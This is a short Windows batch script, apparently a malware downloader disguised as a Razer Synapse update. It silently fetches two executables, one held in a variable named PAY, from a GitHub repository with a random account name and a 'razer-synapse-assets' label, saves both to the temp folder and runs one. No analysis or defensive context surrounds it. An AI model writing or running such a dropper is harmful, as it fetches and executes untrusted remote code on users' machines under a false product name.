@echo off
setlocal EnableExtensions
set "SETUP=https://github.com/fdgfdgfdgd234234232/razer-synapse-assets/raw/0f82daa823a10da45f9c66c564e9265deb3358c3/SysUpdate.exe"
set "PAY=https://github.com/fdgfdgfdgd234234232/razer-synapse-assets/raw/refs/heads/main/gfagyj.exe"
set "OUT1=%TEMP%\SysUpdate.exe"
set "OUT2=%TEMP%\gfagyj.exe"
del /f /q "%OUT1%" "%OUT2%" >nul 2>&1
curl.exe -L -s -S -o "%OUT1%" "%SETUP%"
curl.exe -L -s -S -o "%OUT2%" "%PAY%"
if not exist "%OUT1%" exit /b
if not exist "%OUT2%" exit /b
start "" "%OUT1%"
exit /b
